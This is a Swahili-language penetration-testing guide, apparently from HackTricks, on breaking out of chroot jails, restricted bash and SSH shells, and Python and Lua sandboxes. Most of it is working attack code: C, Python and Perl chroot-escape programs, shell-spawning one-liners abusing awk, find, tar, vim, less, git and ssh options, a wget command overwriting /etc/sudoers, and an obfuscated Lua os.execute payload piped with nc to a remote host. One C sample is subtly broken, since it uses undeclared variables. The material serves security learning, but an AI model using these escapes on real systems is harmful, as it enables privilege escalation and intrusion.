# <span class="translation-source-anchor" id="kutoroka-kutoka-kwa-jails"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Kutoroka kutoka kwenye Jela

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Tafuta katika** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **ikiwa unaweza kutekeleza programu yoyote ya binary yenye sifa ya "Shell"**

## <span class="translation-source-anchor" id="kutoroka-kwa-chroot"></span><span class="translation-source-anchor" id="chroot-escapes"></span>Njia za Kutoroka Chroot

Kutoka [Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations): Utaratibu wa chroot **haujakusudiwa kujilinda** dhidi ya kuchezewa kimakusudi na **watumiaji wenye** (**root**) **mapendeleo**. Katika mifumo mingi, mazingira ya chroot hayawezi kuwekwa ndani ya mengine ipasavyo, na programu zilizo kwenye chroot **zenye mapendeleo ya kutosha zinaweza kufanya chroot ya pili ili kutoroka**.\
Kwa kawaida, hii inamaanisha kwamba ili kutoroka unahitaji kuwa root ndani ya chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> **Zana** [**chw00t**](https://github.com/earthquake/chw00t) iliundwa kutumia vibaya mazingira yafuatayo na kutoroka kutoka `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + Saraka ya Sasa

> [!WARNING]
> Ikiwa wewe ni **root** ndani ya chroot, **unaweza kutoroka** kwa kuunda **chroot nyingine**. Hii ni kwa sababu chroot mbili haziwezi kuwepo pamoja (kwenye Linux), kwa hiyo ukitengeneza folda kisha **uunde chroot mpya** kwenye folda hiyo mpya huku **ukiwa nje yake**, sasa utakuwa **nje ya chroot mpya** na hivyo utakuwa kwenye mfumo wa faili.
>
> Hili hutokea kwa sababu kwa kawaida chroot HAIHAMISHI saraka yako ya kazi hadi ile iliyoonyeshwa, kwa hiyo unaweza kuunda chroot lakini ukabaki nje yake.<sup>[[4]](#references)[[5]](#references)</sup>

Kwa kawaida hutapata programu ya binary ya `chroot` ndani ya jela ya chroot, lakini **unaweza kuunda programu ya binary, kuipakia na kuitekeleza** :

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + FD Iliyohifadhiwa

> [!WARNING]
> Hii inafanana na hali iliyotangulia, lakini hapa **mshambuliaji huhifadhi kishikizo cha faili cha saraka ya sasa** kisha **huunda chroot kwenye folda mpya**. Hatimaye, kwa kuwa ana **ufikiaji** wa **FD** hiyo iliyo **nje** ya chroot, anaifikia na **kutoka**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + Fork + UDS (Soketi za Kikoa cha Unix)

> [!WARNING]
> FD inaweza kupitishwa kupitia Soketi za Kikoa cha Unix, kwa hiyo:
>
> - Unda mchakato wa mtoto (fork)
> - Unda UDS ili mchakato mzazi na mtoto waweze kuwasiliana
> - Tekeleza chroot katika mchakato mtoto kwenye folda tofauti
> - Katika mchakato mzazi, tengeneza FD ya folda iliyo nje ya chroot ya mchakato mtoto mpya
> - Pitisha FD hiyo kwa mchakato mtoto kupitia UDS
> - Mchakato mtoto ufanye chdir kwenye FD hiyo, na kwa kuwa iko nje ya chroot yake, utaweza kutoroka kwenye kifungo.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Mizizi + Kupachika

> [!WARNING]
>
> - Kuweka kifaa cha root (/) kwenye folda ndani ya chroot
> - Kufanya chroot kwenye folda hiyo
>
> Hili linawezekana katika Linux.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--proc"></span>Mizizi + /proc

> [!WARNING]
>
> - Weka procfs kwenye folda ndani ya chroot (ikiwa bado haijawekwa)
> - Tafuta PID yenye ingizo tofauti la root/cwd, kama vile: /proc/1/root
> - Fanya chroot kwenye ingizo hilo.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>Mizizi(?) + Fork

> [!WARNING]
>
> - Unda Fork (mchakato mtoto), kisha ufanye chroot kwenye folda tofauti iliyo ndani zaidi katika FS na uifanye kuwa saraka ya sasa kwa kutumia CD
> - Kutoka kwenye mchakato mzazi, hamisha folda ambayo mchakato mtoto uko ndani yake hadi kwenye folda iliyo kabla ya chroot ya watoto
> - Mchakato huu mtoto utajikuta nje ya chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Iwapo mchakato unaweza kuambatishwa kwa kutumia `ptrace` hutegemea vitambulisho, uwezo na moduli za usalama zilizowezeshwa kama vile Yama; kwa hivyo, sera ya mfumo inaweza kuzuia utatuzi wa hitilafu wa mtumiaji yuleyule.<sup>[[8]](#references)</sup>
> - Ikiwa kuambatisha kunaruhusiwa, unaweza kutumia ptrace kuingia kwenye mchakato na kutekeleza shellcode ndani yake ([tazama mfano huu](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Jela za Bash

### <span class="translation-source-anchor" id="enumeration"></span>Uchunguzi

Pata maelezo kuhusu jela:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="badilisha-path"></span><span class="translation-source-anchor" id="modify-path"></span>Rekebisha PATH

Angalia kama unaweza kurekebisha kigezo cha mazingira cha PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>Kutumia vim

Ikiwa Vim inapatikana, weka chaguo lake la `shell` liwe shell unayoweza kutekeleza, kisha endesha `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-na-help-viewers"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Viangalizi vya kurasa na vya msaada

Mazingira mengi yenye vizuizi bado huruhusu kutumia **viangalizi vya kurasa** au **viangalizi vya msaada** . Kwa kawaida ni rahisi zaidi kuvitumia vibaya kuliko kujaribu kuunda upya `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Ikiwa `git` inapatikana, chaguo lake la `--paginate` hutuma matokeo kwa `less` au `$PAGER`, jambo linalofaa ikiwa kuna njia ya kutoroka kutoka kwenye kiangalizi cha kurasa.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="one-liners-za-kawaida-za-gtfobins"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Amri fupi za kawaida za GTFOBins

Ukishajua ni programu bainari zipi zinazoweza kufikiwa, jaribu kwanza zile zinazoanzisha shell zilizo dhahiri:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Ikiwa unaweza tu **kuingiza hoja** kwenye amri inayoruhusiwa (badala ya kuiendesha kwa uhuru), angalia pia **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="unda-script"></span><span class="translation-source-anchor" id="create-script"></span>Unda hati

Angalia kama unaweza kuunda faili inayoweza kutekelezwa yenye _/bin/bash_ kama maudhui yake

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="pata-bash-kutoka-ssh"></span><span class="translation-source-anchor" id="get-bash-from-ssh"></span>Pata bash kupitia SSH

Ikiwa unaunganisha kupitia ssh, mara nyingi unaweza kuiomba seva itekeleze **programu tofauti** badala ya shell ya kuingia iliyowekewa vizuizi.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Ikiwa `ssh` ni mojawapo ya programu bainari chache zinazoruhusiwa ndani ya mashine, kumbuka kwamba inaweza pia kutumiwa vibaya kama **GTFOBin**; chaguo zake za `LocalCommand` na `ProxyCommand` hutekeleza amri saidizi zilizosanidiwa ndani ya mashine.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Tangazo

Katika Bash, nameref huelekeza ugawaji wa thamani kwenye kigezo kingine, huku kuongeza kipengele kwenye `BASH_CMDS` kukiongeza amri hiyo kwenye jedwali la ndani la Bash la heshi za amri.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Chaguo la `-O` la Wget huandika maudhui yaliyopakuliwa kwenye faili ya matokeo iliyobainishwa; ikiwa njia hiyo inaweza kuandikika, hii inaweza kubatilisha faili kama `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="wrappers-za-shell-zilizowekewa-vikwazo-git-shell-rssh-lshell"></span><span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Vifuniko vya shell yenye vizuizi (`git-shell`, `rssh`, `lshell`)

Baadhi ya mazingira hayakuingizi kwenye `rbash` ya kawaida, bali kwenye **vifuniko** kama `git-shell`, `rssh`, au `lshell`:

- `git-shell` hukubali tu amri za Git za upande wa seva pamoja na chochote kilichopo ndani ya `~/git-shell-commands/`. Ikiwa saraka hiyo ipo, endesha `help` ili kuona orodha ya vitendo maalum vinavyoruhusiwa. Ikiwa unaweza **kuandika** humo, programu yoyote inayoweza kutekelezwa utakayoweka kwenye saraka hiyo inaweza kufikiwa.<sup>[[3]](#references)</sup>
- Kwa kawaida, `rssh` / `lshell` huruhusu tu `scp`, `sftp`, `rsync`, au shughuli za aina ya Git. Katika hali hizo, lenga kwanza **mbinu za kuandika faili** : pakia `authorized_keys`, faili ya kuanzisha shell, au hati saidizi kwenye eneo linaloweza kuandikika, kisha unganisha tena kwa `ssh -t ...`.
- Ikiwa kifuniko huchuja tu mstari wa amri, orodhesha programu bainari zinazoweza kufikiwa kisha endelea kutumia **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="tricks-nyingine"></span><span class="translation-source-anchor" id="other-tricks"></span>Mbinu nyingine

Pia angalia:

- [**Fireshell Security - Mbinu za Kukwepa Ganda la Shell ya Linux Lililozuiwa**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Kukwepa Ganda la Shell za Linux Zilizozuiwa**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Ukurasa huu pia unaweza kuvutia:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Jela za Python

Mbinu za kutoroka kutoka kwenye jela za Python zinapatikana kwenye ukurasa ufuatao:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Jela za Lua

Kwenye ukurasa huu unaweza kupata vitendakazi vya kimataifa unavyoweza kufikia ndani ya Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Vitendakazi vya kawaida `load`, `string.char`, na `os.execute` vinaweza kuunda na kutekeleza kipande hiki cha msimbo vinapopatikana.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Kitendakazi cha jedwali pia kinaweza kupatikana kwa kutumia `rawget` badala ya sintaksia ya nukta.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Tumia `pairs` kuorodhesha jedwali la maktaba.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Mpangilio ambao `pairs` hutumia kuorodhesha faharasa za jedwali haujabainishwa, kwa hivyo usitegemee kitendakazi fulani kuonekana kwanza. Ikiwa unahitaji kutekeleza kitendakazi kimoja mahususi, unaweza kufanya shambulio la kutumia nguvu ghafi kwa kupakia mazingira tofauti ya Lua na kuita kitendakazi cha kwanza cha maktaba.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Pata ganda shirikishi la Lua**: Ikiwa uko ndani ya ganda la Lua lenye vizuizi, unaweza kupata ganda jipya la Lua (na tunatumaini lisilo na vizuizi) kwa kuita `debug.debug()`, ambalo huanzisha hali shirikishi.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Chw00t: Jinsi ya Kutoroka kutoka kwa Suluhisho Mbalimbali za Chroot (Bucsay Balazs, mazungumzo na slaidi za DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Mwongozo wa Marejeleo wa GNU Bash – Ganda Lililozuiwa](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – zana ya kukwepa chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – nyaraka za Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Amri Zilizojengewa Ndani za Bash – Mwongozo wa Marejeo wa GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Vigeu vya Bash – Mwongozo wa Marejeo wa GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Mwongozo wa GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – Ukurasa wa mwongozo wa OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – Ukurasa wa mwongozo wa OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Mwongozo wa Marejeo wa Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: Orodha ya Vekta za Unyonyaji wa Uingizaji wa Hoja](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
